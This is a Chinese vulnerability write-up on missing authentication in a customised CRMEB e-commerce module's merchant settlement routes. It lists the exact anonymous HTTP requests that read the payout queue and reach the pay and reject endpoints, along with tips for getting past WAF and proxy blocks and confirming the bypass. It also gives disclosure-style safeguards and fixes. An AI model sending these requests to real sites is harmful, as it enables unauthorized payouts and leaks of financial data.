# CRMEB /sys/profit_pool/settle 商户结算出款队列整组零鉴权

> 同根因的兄弟条目：
> - `crmeb-sys-profit-pool-unauth-pii-write`（id 594）：profit_pool 主路由组整组读写面总览
> - `crmeb-profit-pool-unauth-mint-points-to-coupon-liability-cha`（id 618）：grant_consume → release → 兑券资金铸造链
> 本条只补 **settle（商户结算/出款）子路由**，是 594 表格里未覆盖的一组。

## 1. 适用面与前置

- CRMEB（PHP）电商/分销系统，后台管理路由前缀 `/sys`（adminapi）。
- 站点在 `/sys/profit_pool` 下有二开「权益池 / 资金池 / 商户结算」模块，含 `settle` 子集。
- **无需账号、Cookie、Token、Authorization。** 公网 https 可达即可。
- 建议 `curl --noproxy '*'` 直连源站：本地代理会改源 IP，WAF 会拦成 403/空包，容易误判「接口不存在」。

## 2. 路由清单（实测）

| 路由 | 方法 | 无凭据结果 | 定性 |
|---|---|---|---|
| `/sys/profit_pool/settle/stats` | GET | 200 `{"status":200,"message":"success","data":{"pending_count":0,"pending_amount":0}}` | 出款队列统计泄露 |
| `/sys/profit_pool/settle/lst` | GET | 200 `{"status":200,"message":"success","data":{"count":0,"list":[]}}` | 出款队列明细泄露 |
| `/sys/profit_pool/settle/pay/{id}` | POST | 400 `{"status":400,"message":"结算申请不存在"}` | **越过鉴权进入业务层（确认打款）** |
| `/sys/profit_pool/settle/reject/{id}` | POST | 400 `{"status":400,"message":"结算申请不存在"}` | **越过鉴权进入业务层（驳回）** |
| `/sys/user/extract/lst` | GET | 400 `{"status":400,"message":"请登录"}` | 负控：全站鉴权正常 |

## 3. 复现步骤

### 3.1 读队列统计（只读，安全可重复）

```
GET /sys/profit_pool/settle/stats HTTP/1.1
Host: <target>
User-Agent: curl/8.x
Accept: */*
```

```
HTTP/1.1 200 OK
{"status":200,"message":"success","data":{"pending_count":0,"pending_amount":0}}
```

### 3.2 读队列列表

```
GET /sys/profit_pool/settle/lst?page=1&limit=5 HTTP/1.1
Host: <target>
Accept: */*
```

```
HTTP/1.1 200 OK
{"status":200,"message":"success","data":{"count":0,"list":[]}}
```

`count` > 0 时 `list[]` 即真实结算单（含单据 id / 金额 / 商户等），可据此判断出款队列规模。

### 3.3 写路由「越过鉴权」判定（**只用不存在的 id**）

```
POST /sys/profit_pool/settle/pay/999999 HTTP/1.1
Host: <target>
Content-Type: application/json

{"reason":"probe","remark":"probe"}
```

```
HTTP/1.1 200 OK
{"status":400,"message":"结算申请不存在"}
```

`reject/999999` 同法、同回显。

判据：鉴权正常时应返回 `{"status":400,"message":"请登录"}`；返回的是**业务对象不存在**，
说明请求已穿过鉴权中间件、到达控制器并进入业务查询 ⇒ 该路由无访问控制。

### 3.4 负控（必做）

```
GET /sys/user/extract/lst?page=1&limit=1
→ {"status":400,"message":"请登录"}

GET /sys/system/admin/lst?page=1&limit=5
→ {"status":400,"message":"请登录"}
```

只有「其它 /sys 拦、settle 不拦」，才能定性为该子路由独立漏挂鉴权，
排除「全站无鉴权 / 网关整体放行 / 伪造 success 包」。

## 4. 判据速记

| 现象 | 结论 |
|---|---|
| `settle/stats` 200 + `pending_count/pending_amount` | 出款队列统计非预期可读 |
| `settle/lst` 200 + data.count/list | 结算单明细非预期可读 |
| `pay/{id}` / `reject/{id}` 返回「结算申请不存在」 | **已越过鉴权，写能力成立** |
| `pay/{id}` 返回「请登录」 | 该路由已修，或版本/二开方式不同 |
| 404 | 部署无此模块，别硬套 |
| 200 但 `count=0` | 接口通、当前无单据；只影响「当下有没钱可动」，不改变定性 |
| 403 / 空包 | 大概率走了代理，加 `--noproxy '*'` 重测 |

## 5. 影响

- 匿名者可读出款队列规模与待付金额，并拿到结算单 id 后**直接确认打款或驳回**。
- 该能力等同管理员出款操作：队列有真实提现单时可被非预期者放行（资金外流）
  或批量驳回（业务中断/纠纷）。
- 本次实测队列 `count=0`，未触碰任何真实单据，**资金影响为潜在而非已发生**。

## 6. 操作纪律

- 先只读取证（stats / lst），这是核心证据，可安全重复。
- 写路由一律用**不存在的 id**（如 999999）证明越过鉴权；**严禁**对真实 id 调 pay/reject ——
  那是真实放款/驳回，属资金副作用操作。
- 若 lst 里已有真实单据：记录 id 与金额即可，不要顺手验证。
- 落盘脱敏：商户名、单号按需打码。

## 7. 失败常见原因

- 用本地 HTTP 代理 → 源 IP 变化被 WAF 拦成 403/空包，误判接口不存在。
- 路由名猜错：settle 为二开命名，原生 CRMEB 无此路由；`/sys/profit_pool/settle/list`、
  `settles` 等变体可再试，但以 404 与 200 的对照为准。
- 只看了 200 状态码：部分被拦请求也回 200 + `{"status":400,...}`，必须读 body 的 message。
- 把「结算申请不存在」当成接口不可用 —— 那恰恰是漏洞成立的证据。
- 站改版后参数体变化（如需要 `admin_id`）：以把 id 换成不存在的号仍返回业务错误为准。

## 8. 修复建议

1. `/sys/profit_pool` 路由组（含 settle）统一挂 CRMEB 管理员鉴权中间件，与 `/sys/order` 对齐；
2. `pay/reject` 增加二次确认、操作审计与幂等令牌；
3. 出款队列接口限频，禁止匿名枚举 id。